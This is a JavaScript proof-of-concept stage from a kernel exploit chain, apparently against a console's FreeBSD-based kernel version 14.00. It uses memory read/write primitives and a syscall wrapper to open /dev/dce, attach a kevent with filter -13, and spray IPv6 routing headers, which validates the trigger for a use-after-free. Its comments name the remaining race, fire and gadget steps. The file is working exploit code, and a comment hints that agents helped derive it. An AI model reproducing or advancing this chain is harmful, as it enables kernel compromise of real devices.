// F7 trigger validation v3: dup2 failed (-1), so use the DETERMINISTIC dce fd directly. Both prior
// runs gave dce_open=8 with the sequence [usock,ubind,dceopen,...], so hardcode kevent ident=8 (the
// real /dev/dce fd). Tests whether kevent(filter=-13) attaches when ident is a valid dce fd.
//   kevent=0  => F7 trigger validated (filter -13 correct, isfd=1 needs a dce-fd ident).
//   EINVAL    => filter number is not -13 on 14.00; re-derive.
//   EBADF/other on ident => dce fd != 8 this run; adjust.
// NON-DESTRUCTIVE (attach-only, no free/race/fire). Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '2': 'ENOENT', '9': 'EBADF', '14': 'EFAULT', '22': 'EINVAL', '38': 'ENOSYS', '45': 'EOPNOTSUPP' };
  return m['' + n] || `errno=${n}`;
}

const SYS_OPEN = 0x5, SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_SETSOCKOPT = 0x69;
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const LVL_IPV6 = 41, OPT_RTHDR = 51;
const DCE_FILTER = 0xfff3;   // (short)-13
const EV_ADD = 0x0001;
const DCE_FD = 8;            // deterministic /dev/dce fd for this call layout (observed twice)
const PORT = 0x3039;
// AF_INET, AF_INET6, SOCK_DGRAM, O_RDWR from core.js.

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const kev = malloc(0x20);
  for (let i = 0; i < 0x20; i += 8) write64(kev + i, 0n);
  write64(kev + 0x00, BigInt(DCE_FD)); // ident = dce fd (8)
  write16(kev + 0x08, DCE_FILTER);     // filter = -13
  write16(kev + 0x0a, EV_ADD);         // flags = EV_ADD

  const rbuf = malloc(152);
  for (let i = 0; i < 152; i += 8) write64(rbuf + i, 0xb7b7b7b7b7b7b7b7n);
  write8(rbuf + 0, 0); write8(rbuf + 1, 0x12); write8(rbuf + 2, 0); write8(rbuf + 3, 9);
  write32(rbuf + 4, 0);

  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  st = { scratch_off: scratch - backing };

  const usock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  const ubind = poc_syscall(SYS_BIND, [0, sa, 16]);
  const dceopen = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  const kq = poc_syscall(SYS_KQUEUE, []);
  const kevc = poc_syscall(SYS_KEVENT, [0, kev, 1, 0, 0, 0]);
  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]);
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]);
  const isock = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
  const rthc = poc_syscall(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, rbuf, 152]);

  usock.forward = [{ to: ubind, arg: 0 }, { to: csend, arg: 0 }, { to: crecv, arg: 0 }];
  kq.forward = [{ to: kevc, arg: 0 }];
  isock.forward = [{ to: rthc, arg: 0 }];
  errcall.forward = [{ to: csend, arg: 1 }];

  // slots: 0 getpid,1 usock,2 ubind,3 dceopen,4 kq,5 kevc,6 errno,7 csend,8 crecv,9 isock,10 rthc
  st.dceopen = 3; st.kq = 4; st.kevc = 5; st.usock = 1; st.ubind = 2; st.crecv = 8; st.rthc = 10;
  return [usock, ubind, dceopen, kq, kevc, errcall, csend, crecv, isock, rthc];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('F7V3', 'state missing'); flush_beacons(); return; }
  const dce = res32(st.dceopen), kq = res32(st.kq), kev = res32(st.kevc), rth = res32(st.rthc);
  const carrier_ok = res32(st.usock) >= 0 && res32(st.ubind) === 0 && res32(st.crecv) === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;
  beacon('F7V3', `dce_open=${dce} (ident used=${DCE_FD}) kqueue=${kq} kevent=${kev} kevent_errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'} rthdr152=${rth}`);
  flush_beacons();

  let v;
  if (dce !== DCE_FD) v = `dce_open=${dce} != assumed ident ${DCE_FD} — fd layout drifted; set ident=${dce} and rerun.`;
  else if (kev === 0) v = `F7 TRIGGER VALIDATED: kevent(filter=-13, ident=dce_fd) ATTACHES on 14.00. The dce-event filter is -13 and isfd=1 (needs the dce fd as ident). UAF arm path confirmed; only close-race + fire + 14.00 gadget-addr remain. (No free/race/fire done.)`;
  else if (carrier_ok && errno_val === 22) v = `STILL EINVAL with ident=dce_fd(${DCE_FD}) => dce-event filter is NOT -13 on 14.00 (agents derived from 14.22). Re-derive: sweep negative filter numbers, or RE the 14.00 kqueue filter table. F7 trigger blocked until found.`;
  else v = `kevent=${kev} errno=${carrier_ok ? errname(errno_val) : '?'} — inspect.`;
  beacon('F7V3', `VERDICT ${v}`);
  flush_beacons();
}
